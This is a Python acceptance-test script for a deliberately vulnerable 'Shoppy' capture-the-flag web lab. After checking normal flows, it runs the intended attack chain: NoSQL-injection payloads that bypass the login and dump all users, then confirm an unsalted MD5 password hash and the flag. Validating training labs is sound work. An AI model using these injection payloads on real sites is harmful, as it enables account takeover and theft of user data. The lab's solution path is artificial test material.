#!/usr/bin/env python3
"""Acceptance tests for the Shoppy Web Lab (Seed, normal business, and external E2E)."""
from __future__ import annotations

import hashlib
import json
import os
import sys
import urllib.error
import urllib.parse
import urllib.request
from http.cookiejar import CookieJar
from pathlib import Path


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def make_client(follow_redirects: bool = True):
    cj = CookieJar()
    handlers = [urllib.request.HTTPCookieProcessor(cj)]
    if not follow_redirects:
        handlers.append(NoRedirect())
    return urllib.request.build_opener(*handlers), cj


def fetch(opener, url: str, method: str = "GET", data: bytes | None = None, headers: dict | None = None):
    req = urllib.request.Request(url, data=data, method=method, headers=headers or {})
    try:
        with opener.open(req, timeout=10) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as err:
        return err.code, dict(err.headers), err.read().decode("utf-8", errors="replace")


def main() -> None:
    base_url = os.environ.get("SHOPPY_URL", "http://127.0.0.1:18080").rstrip("/")
    manifest_path = Path(os.environ.get("MANIFEST_PATH", "labs/shoppy/flags/manifest.json"))
    manifest = json.loads(manifest_path.read_text(encoding="utf-8"))
    expected_flag = manifest["flags"][0]["value"]

    # 1. Health & public landing page (Seed check)
    opener, _ = make_client(follow_redirects=True)
    status, _, body = fetch(opener, f"{base_url}/healthz")
    assert status == 200 and '"mongodb":"ok"' in body.replace(" ", ""), f"healthz failed: {status} {body}"

    status, _, body = fetch(opener, f"{base_url}/")
    assert status == 200, f"GET / failed: {status}"
    assert "Shoppy Wait Page" in body, "missing page title"
    assert "Studio Wireless Headphones" in body, "missing seeded product on landing page"
    assert "2 people waiting for launch." in body, f"unexpected initial subscriber count in body"
    assert expected_flag not in body, "flag leaked on public landing page"

    # Static assets locally served (no external CDN)
    for asset in ("/css/bootstrap.min.css", "/css/shoppy.css", "/js/bootstrap.bundle.min.js", "/js/countdown.js"):
        st, _, _ = fetch(opener, f"{base_url}{asset}")
        assert st == 200, f"static asset {asset} failed: {st}"

    # 2. Unauthenticated access boundaries
    no_redir, _ = make_client(follow_redirects=False)
    for protected in ("/admin", "/admin/search-users"):
        st, hdrs, _ = fetch(no_redir, f"{base_url}{protected}")
        assert st == 302 and hdrs.get("Location", "").endswith("/login"), f"{protected} should redirect to /login, got {st}"

    st, _, _ = fetch(opener, f"{base_url}/exports/export-search.json")
    assert st == 404, f"export-search.json should not exist before search, got {st}"

    # 3. Normal business flows: subscribe + valid login + add product + normal search
    sub_data = urllib.parse.urlencode({"email": "normal.tester@shoppy.test"}).encode()
    st, _, body = fetch(opener, f"{base_url}/subscribe", method="POST", data=sub_data)
    assert st == 200 and "You are on the early-access list" in body, f"subscribe failed: {st}"
    assert "3 people waiting for launch." in body, "subscriber count did not increment"

    # Wrong credentials must fail
    bad_login = urllib.parse.urlencode({"username": "admin", "password": "wrongpassword"}).encode()
    st, _, body = fetch(opener, f"{base_url}/login", method="POST", data=bad_login)
    assert st == 200 and "Wrong Credentials" in body, f"wrong login did not show error: {st}"

    # Valid credentials login (josh / remembermethisway)
    norm_opener, _ = make_client(follow_redirects=True)
    good_login = urllib.parse.urlencode({"username": "josh", "password": "remembermethisway"}).encode()
    st, _, body = fetch(norm_opener, f"{base_url}/login", method="POST", data=good_login)
    assert st == 200 and "Shoppy Admin" in body and "Signed in as <strong>josh</strong>" in body, "normal login failed"

    # Add pre-launch product
    prod_data = urllib.parse.urlencode({
        "sku": "SHP-TST-999",
        "name": "USB-C Dock Hub",
        "category": "Accessories",
        "price": "59.50",
    }).encode()
    st, _, body = fetch(norm_opener, f"{base_url}/admin/products", method="POST", data=prod_data)
    assert st == 200 and "USB-C Dock Hub" in body, "normal product creation failed"

    # Normal single-user search
    st, _, body = fetch(norm_opener, f"{base_url}/admin/search-users?username=admin")
    assert st == 200 and "Export Ready" in body and "1 record(s) matched." in body, "normal user search failed"

    # 4. External player path E2E: NoSQLi auth bypass -> search-users dump -> crackable josh MD5 -> exact Flag
    atk_opener, _ = make_client(follow_redirects=True)
    bypass_payload = urllib.parse.urlencode({"username": "admin' || 'a'=='a", "password": "invalid"}).encode()
    st, _, body = fetch(atk_opener, f"{base_url}/login", method="POST", data=bypass_payload)
    assert st == 200 and "Shoppy Admin" in body, "NoSQLi auth bypass failed"

    dump_query = urllib.parse.quote("' || '1'=='1")
    st, _, body = fetch(atk_opener, f"{base_url}/admin/search-users?username={dump_query}")
    assert st == 200 and "2 record(s) matched." in body, f"NoSQLi user dump failed: {st}"

    st, _, export_raw = fetch(atk_opener, f"{base_url}/exports/export-search.json")
    assert st == 200, f"failed to fetch export-search.json: {st}"
    exported = json.loads(export_raw)
    assert len(exported) == 2, f"expected 2 users in export, got {len(exported)}"

    by_user = {u["username"]: u for u in exported}
    assert "admin" in by_user and "josh" in by_user, "missing admin/josh in export"
    expected_josh_md5 = hashlib.md5(b"remembermethisway").hexdigest()
    assert by_user["josh"]["password"] == expected_josh_md5, "josh MD5 hash mismatch"
    assert expected_flag in by_user["josh"].get("notes", ""), "exact web flag not found in josh export record"

    print("ALL_SHOPPY_TESTS_PASSED")


if __name__ == "__main__":
    try:
        main()
    except AssertionError as exc:
        print(f"TEST_FAILED: {exc}", file=sys.stderr)
        sys.exit(1)
